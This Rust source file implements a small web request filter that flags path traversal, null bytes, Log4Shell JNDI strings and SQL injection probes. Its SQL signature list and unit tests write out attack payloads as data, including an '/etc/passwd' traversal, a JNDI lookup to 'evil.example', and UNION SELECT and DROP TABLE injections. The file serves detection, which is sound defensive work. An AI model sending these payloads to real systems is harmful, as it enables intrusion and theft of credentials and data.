//! A short list of unambiguous attack patterns, checked against every request.
//!
//! This is not a general web application firewall and makes no claim to match OWASP CRS, which
//! runs hundreds of rules tuned over years against real traffic. Every rule here exists because
//! it is a structural signature essentially never found in legitimate text: a benign search for
//! "union of two sets" does not also contain the literal phrase "union select". Keeping the list
//! short, instead of importing a large rule set wholesale, is a deliberate trade: fewer patterns
//! that are each almost certainly right, rather than many that need a tuning pass to stop
//! blocking real visitors. A determined attacker who reads this file can write around every rule
//! in it; what it catches is the much larger volume of automated, unsophisticated scanning that
//! throws the same handful of payloads at every site it finds.

use hyper::HeaderMap;

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Rule {
    /// `../` (or an encoded form of it) trying to leave the site's own tree.
    PathTraversal,
    /// A literal null byte, once used to truncate a filename past a check.
    NullByte,
    /// `${jndi:...}`, the unobfuscated Log4Shell payload.
    Jndi,
    /// A tautology, a stacked query, or a timing probe from an automated SQL injection scan.
    SqlProbe,
}

impl Rule {
    pub fn name(self) -> &'static str {
        match self {
            Self::PathTraversal => "path traversal",
            Self::NullByte => "a null byte",
            Self::Jndi => "a Log4Shell probe",
            Self::SqlProbe => "a SQL injection probe",
        }
    }
}

fn contains_ci(haystack: &str, needle: &str) -> bool {
    haystack.len() >= needle.len() && haystack.as_bytes().windows(needle.len()).any(|w| w.eq_ignore_ascii_case(needle.as_bytes()))
}

fn hex_digit(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

/// A conservative percent-decoder: `%XX` becomes its byte, a form's `+` becomes a space when
/// asked for, and anything else, including a lone `%` not followed by two hex digits, is left
/// alone. Good enough to see through the plain encoding real scanning tools use; not a full,
/// spec-correct URI decoder, and it is only ever used to look for a pattern, never to decide
/// what the path or query actually names.
fn decode(s: &str, plus_is_space: bool) -> String {
    let bytes = s.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%'
            && i + 2 < bytes.len()
            && let (Some(h), Some(l)) = (hex_digit(bytes[i + 1]), hex_digit(bytes[i + 2]))
        {
            out.push(h * 16 + l);
            i += 3;
            continue;
        }
        out.push(if plus_is_space && bytes[i] == b'+' { b' ' } else { bytes[i] });
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

fn has_traversal(decoded: &str) -> bool {
    decoded.contains("../") || decoded.contains("..\\")
}

fn has_jndi(s: &str) -> bool {
    contains_ci(s, "${jndi:")
}

/// `sleep(`, `pg_sleep(` or `benchmark(` followed by a number and a closing paren: the shape of
/// a time-based blind injection probe, not of code or text that happens to mention sleeping.
fn has_sleep_probe(s: &str) -> bool {
    for prefix in ["sleep(", "pg_sleep(", "benchmark("] {
        let lower_len = prefix.len();
        let bytes = s.as_bytes();
        let mut i = 0;
        while i + lower_len <= bytes.len() {
            if bytes[i..i + lower_len].eq_ignore_ascii_case(prefix.as_bytes()) {
                let rest = &s[i + lower_len..];
                let digits: &str = rest.trim_start_matches(|c: char| c.is_ascii_digit() || c == ',' || c.is_whitespace());
                if digits.len() < rest.len() && digits.starts_with(')') {
                    return true;
                }
            }
            i += 1;
        }
    }
    false
}

const SQL_SIGNATURES: &[&str] =
    &["union select", "union all select", "' or '1'='1", "\" or \"1\"=\"1", "or 1=1--", "or 1=1#", "; drop table", "; drop database"];

fn has_sql_probe(s: &str) -> bool {
    SQL_SIGNATURES.iter().any(|sig| contains_ci(s, sig)) || has_sleep_probe(s)
}

/// Only the headers an attacker can set, and that a scanner realistically abuses to deliver a
/// Log4Shell payload to a logging call deep in an application.
const CHECKED_HEADERS: &[&str] = &["user-agent", "referer", "x-forwarded-for", "x-api-version"];

/// The one rule a request matches, checked over its path, its query and a short list of headers.
/// Never looks at the body: nothing here needs it, and a body can be arbitrarily large.
pub fn check(path: &str, query: Option<&str>, headers: &HeaderMap) -> Option<Rule> {
    let parts = std::iter::once(path).chain(query);
    let decoded: Vec<String> = parts.clone().map(|p| decode(p, false)).collect();
    if decoded.iter().any(|p| has_traversal(p)) {
        return Some(Rule::PathTraversal);
    }
    if decoded.iter().any(|p| p.contains('\0')) {
        return Some(Rule::NullByte);
    }
    let header_values = CHECKED_HEADERS.iter().filter_map(|h| headers.get(*h)).filter_map(|v| v.to_str().ok());
    if decoded.iter().map(String::as_str).chain(header_values).any(has_jndi) {
        return Some(Rule::Jndi);
    }
    // Form-encoded, so a `+` here is a space: `union+select`, not a literal plus.
    if query.is_some_and(|q| has_sql_probe(&decode(q, true))) {
        return Some(Rule::SqlProbe);
    }
    None
}

#[cfg(test)]
mod tests {
    use hyper::header::{HeaderName, HeaderValue};

    use super::*;

    fn headers(pairs: &[(&'static str, &'static str)]) -> HeaderMap {
        let mut h = HeaderMap::new();
        for (k, v) in pairs {
            h.insert(HeaderName::from_static(k), HeaderValue::from_str(v).unwrap());
        }
        h
    }

    #[test]
    fn traversal_fires_on_the_real_shapes_only() {
        assert_eq!(check("/files/../../etc/passwd", None, &HeaderMap::new()), Some(Rule::PathTraversal));
        assert_eq!(check("/files", Some("a=..%2f..%2fetc%2fpasswd"), &HeaderMap::new()), Some(Rule::PathTraversal));
        assert_eq!(check("/a/dotted..name", None, &HeaderMap::new()), None, "a dot in a name is not a traversal");
        assert_eq!(check("/my..folder/file", Some("q=..something"), &HeaderMap::new()), None, "two dots alone, no slash");
    }

    #[test]
    fn a_null_byte_fires_in_path_or_query() {
        assert_eq!(check("/upload/shell.php%00.jpg", None, &HeaderMap::new()), Some(Rule::NullByte));
        assert_eq!(check("/x", Some("file=a%00b"), &HeaderMap::new()), Some(Rule::NullByte));
        assert_eq!(check("/x00page", None, &HeaderMap::new()), None, "the literal characters, not the escape");
    }

    #[test]
    fn jndi_is_checked_in_headers_too() {
        assert_eq!(check("/", None, &headers(&[("user-agent", "${jndi:ldap://evil.example/a}")])), Some(Rule::Jndi));
        assert_eq!(check("/${jndi:rmi://x}", None, &HeaderMap::new()), Some(Rule::Jndi));
        assert_eq!(check("/", None, &headers(&[("accept", "application/${jndi:x}")])), None, "not a header a scanner would use, so not checked");
        assert_eq!(check("/", None, &headers(&[("user-agent", "Mozilla/5.0 interested in JNDI lookups")])), None, "the word, not the syntax");
    }

    #[test]
    fn sql_probes_are_specific_phrases_not_single_words() {
        assert_eq!(check("/x", Some("id=1 UNION SELECT username,password FROM users"), &HeaderMap::new()), Some(Rule::SqlProbe));
        assert_eq!(check("/x", Some("q=admin' or '1'='1"), &HeaderMap::new()), Some(Rule::SqlProbe));
        assert_eq!(check("/x", Some("id=1; DROP TABLE users;--"), &HeaderMap::new()), Some(Rule::SqlProbe));
        assert_eq!(check("/x", Some("id=1 AND SLEEP(5)"), &HeaderMap::new()), Some(Rule::SqlProbe));
        assert_eq!(check("/x", Some("q=union+of+two+sets"), &HeaderMap::new()), None, "the word union alone is not a probe");
        assert_eq!(check("/x", Some("q=please+select+an+option"), &HeaderMap::new()), None);
        assert_eq!(check("/x", Some("note=I+slept+well"), &HeaderMap::new()), None, "sleep as a word, not a call");
        assert_eq!(check("/x", Some("code=asleep(x)"), &HeaderMap::new()), None, "no digit before the close paren, so not the shape of a probe");
    }

    #[test]
    fn a_clean_request_matches_nothing() {
        assert_eq!(check("/blog/my-trip-to-the-lake", Some("page=2&sort=date"), &headers(&[("user-agent", "Mozilla/5.0")])), None);
    }
}
